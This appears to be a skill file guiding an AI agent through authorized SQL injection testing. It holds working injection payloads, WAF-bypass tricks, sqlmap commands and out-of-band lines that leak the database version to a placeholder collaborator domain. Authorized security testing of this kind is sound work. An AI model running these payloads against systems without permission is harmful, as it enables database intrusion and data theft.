---
name: sqli
description: "Invoke this skill when the task is testing for SQL injection vulnerabilities on an authorized target: error-based, blind boolean, blind time-based, and out-of-band SQLi in HTTP parameters, headers, JSON/XML bodies, and second-order sinks. Covers detection, exploitation proof, and schema enumeration sufficient to establish impact. Bug bounty and authorized engagement use only."
---

# SQL Injection Testing

Under an **authorized** engagement, find SQL injection vulnerabilities and prove their impact with the minimum database read necessary to establish the severity tier. The standing finding quality gates and the adversarial gate apply throughout. Never dump full tables of real user data — one row from a sensitive table (or the table's column names alone) is sufficient proof of data exposure.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Detecting injection via error messages, boolean differences, or time delays | Extracting bulk user data, PII, or payment records |
| Reading the DB version, current user, and database name to establish impact | Writing to, modifying, or deleting any data |
| Reading one row from a sensitive table (e.g., users) to prove access — mask real values in the report | Exfiltrating full tables or performing data theft beyond minimum proof |
| Reading the schema (table names, column names) of one sensitive table | Using `xp_cmdshell`, `INTO OUTFILE`, or UDF escalation to reach OS command execution on production |
| OS command execution via SQLi only in a lab/staging instance the program explicitly covers | Using discovered credentials or hashes to authenticate anywhere |

Proof of a critical SQLi: DB version + current DB user + one column name from the users/accounts table. That establishes arbitrary read without bulk extraction.

## Phase 1: injection point discovery

Test every user-controlled value that reaches a database query:

- [ ] URL query parameters: `?id=`, `?search=`, `?category=`, `?order=`, `?sort=`.
- [ ] URL path segments: `/user/1`, `/product/widget-name`.
- [ ] POST body fields: form fields, JSON keys and values, XML element content.
- [ ] HTTP headers: `User-Agent`, `Referer`, `X-Forwarded-For`, `Cookie` values, `X-Custom-*`.
- [ ] Search and filter boxes, pagination parameters.
- [ ] Second-order sinks: values stored in one request and used in a query in a later request (username in profile update used in an admin search query).
- [ ] GraphQL arguments: string arguments on queries and mutations.

## Phase 2: detection probes

For each candidate, apply in order. Record the full request/response for each probe.

### Error-based detection

```sql
'                          -- triggers syntax error in most DBs
''                         -- escaped quote: should NOT error (compare responses)
\                          -- MySQL escape sequence
1'--                       -- comment out the rest of the query
1' AND '1'='1              -- tautology
1' AND '1'='2              -- contradiction (different response = boolean injection)
1; SELECT 1--              -- stacked query attempt
```

A syntax error message containing DB internals (`ORA-`, `MySQL`, `PG::`, `SQLite`, `Microsoft OLE DB`, `Unclosed quotation`) confirms error-based SQLi.

### Boolean blind detection

```sql
1 AND 1=1--    (true condition — same response as baseline)
1 AND 1=2--    (false condition — different response)
' AND '1'='1'--
' AND '1'='2'--
```

A consistent, reproducible difference in response length, content, or HTTP status between the true and false payloads confirms boolean blind SQLi.

### Time-based blind detection (use sparingly — imposes real delay on the server)

```sql
-- MySQL
1 AND SLEEP(5)--
-- PostgreSQL
1; SELECT pg_sleep(5)--
-- MSSQL
1; WAITFOR DELAY '0:0:5'--
-- Oracle
1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
-- SQLite
1 AND 1=(SELECT 1 FROM sqlite_master WHERE SLEEP(5))
```

Only use time-based probes after boolean blind fails. A consistent ~5-second delay confirms blind SQLi. Send at most 3 timing probes per parameter.

### Out-of-band detection (DNS callback — preferred for blind SQLi)

```sql
-- MySQL (requires FILE privilege)
SELECT LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.your-collab.oast.pro\\a'))
-- MSSQL (xp_dirtree)
'; EXEC master..xp_dirtree '//your-collab.oast.pro/a'--
-- PostgreSQL
COPY (SELECT '') TO PROGRAM 'nslookup your-collab.oast.pro'
```

Use `interactsh-client` for the callback. A DNS ping to your collaborator domain confirms blind SQLi without timing issues.

## Phase 3: DB fingerprinting (after injection is confirmed)

Identify the database engine to select the correct exploitation syntax:

| Probe | MySQL | PostgreSQL | MSSQL | Oracle | SQLite |
|-------|-------|------------|-------|--------|--------|
| `SELECT @@version` | ✓ | | ✓ | | |
| `SELECT version()` | ✓ | ✓ | | | |
| `SELECT banner FROM v$version` | | | | ✓ | |
| `SELECT sqlite_version()` | | | | | ✓ |
| Error message prefix | `You have an error in your SQL syntax` | `PG::` | `Incorrect syntax` | `ORA-` | `near "..."` |

Record DB version and current DB user (`USER()`, `current_user`, `USER_NAME()`, `SYS_CONTEXT`) as the minimum impact proof for a confirmed injection.

## Phase 4: impact proof (minimum extraction)

Extract only what is necessary to establish the severity tier. Stop as soon as you have enough:

**Tier 1 — Low/Medium (injection confirmed, no sensitive data):**
- DB version + current user + DB name. No table reads.

**Tier 2 — High (sensitive schema accessible):**
- Table names from `information_schema.tables` (MySQL/PG/MSSQL) filtered to user/account/order/payment tables.
- Column names from `information_schema.columns` for one sensitive table.
- **Stop here.** Column names alone prove the data is reachable.

**Tier 3 — Critical (sensitive data readable):**
- One row from a sensitive table. Mask real values: replace email with `u***@***.com`, replace password hash with `[HASH REDACTED]` in the finding body. Keep the unmasked value in the evidence attachment.

```sql
-- MySQL: table names
SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 10--
-- PostgreSQL
SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 10--
-- MSSQL
SELECT TOP 10 table_name FROM information_schema.tables--
-- Oracle
SELECT table_name FROM all_tables WHERE rownum<=10--

-- MySQL: one row from users table
SELECT user,email FROM users LIMIT 1 OFFSET 0--
```

## Phase 5: sqlmap (automated validation, not discovery)

Use sqlmap **only after manual detection confirms injection** to validate the finding and enumerate the schema. Do not use sqlmap as the primary discovery tool — it generates excessive traffic and may trip WAFs or trigger lockouts.

```bash
# Validate a confirmed GET parameter injection
sqlmap -u "https://target.example.com/item?id=1" -p id --batch --level=1 --risk=1 \
  --dbs --no-cast --technique=BEUST

# Validate a confirmed POST body injection
sqlmap -u "https://target.example.com/login" --data="user=admin&pass=x" -p user \
  --batch --level=1 --risk=1 --current-db --current-user

# List tables in the identified database (replace 'appdb')
sqlmap -u "https://target.example.com/item?id=1" -p id --batch \
  -D appdb --tables

# Dump one row from a table to prove access (not bulk)
sqlmap -u "https://target.example.com/item?id=1" -p id --batch \
  -D appdb -T users --dump --start=1 --stop=1
```

**sqlmap flags to always include:**
- `--batch`: no interactive prompts.
- `--level=1 --risk=1`: minimum probe set; increase only if confirmed and program allows aggressive scanning.
- `--technique=BEUST`: skip time-based (`T`) first; add it back only if other techniques fail.
- Never use `--os-shell`, `--os-cmd`, `--file-write`, `--file-read` on production targets.

## Phase 6: WAF bypass (if initial probes are blocked)

If a WAF blocks standard payloads, attempt common bypass techniques before concluding the endpoint is not injectable:

- [ ] Case variation: `SeLeCt`, `uNiOn`.
- [ ] Comment insertion: `UN/**/ION`, `SE/**/LECT`.
- [ ] URL double-encoding: `%27` for `'`, `%2527` for double-encode.
- [ ] Whitespace substitution: tab `%09`, newline `%0a`, form feed `%0c`.
- [ ] `sqlmap --tamper=space2comment,between,randomcase` for automated bypass attempts.
- [ ] HTTP parameter pollution: duplicate the parameter.

Record which bypass technique succeeded as part of the finding — WAF bypass is an amplifying factor in severity.

## Tools

| Tool | Use | Notes |
|---|---|---|
| curl | Manual probe injection | Always available |
| sqlmap | Automated validation after manual confirmation | Available in image; use `--batch --level=1 --risk=1` |
| interactsh-client | Out-of-band DNS callback for blind SQLi | `interactsh-client -server oast.pro` |
| ffuf | Parameter discovery before injection testing | Pairs with api-recon |
| jwt_tool | If auth token carries SQL-injectable claims | Covered in api-security; reference here |

## Completion self-check

- [ ] Every parameter from Phase 1 was tested with at minimum the error-based probes.
- [ ] Boolean blind was confirmed with ≥ 3 consistent true/false response pairs before claiming it.
- [ ] Time-based probes were sent at most 3 times per parameter, with ≥ 2 consistent delays.
- [ ] DB version and current user were extracted for every confirmed injection.
- [ ] Schema enumeration stopped at column names; no full table dump was performed.
- [ ] Any row read from a sensitive table has masked values in the finding body.
- [ ] sqlmap was run with `--level=1 --risk=1` and no OS-level flags on production targets.
- [ ] WAF bypass techniques used are documented in the finding.
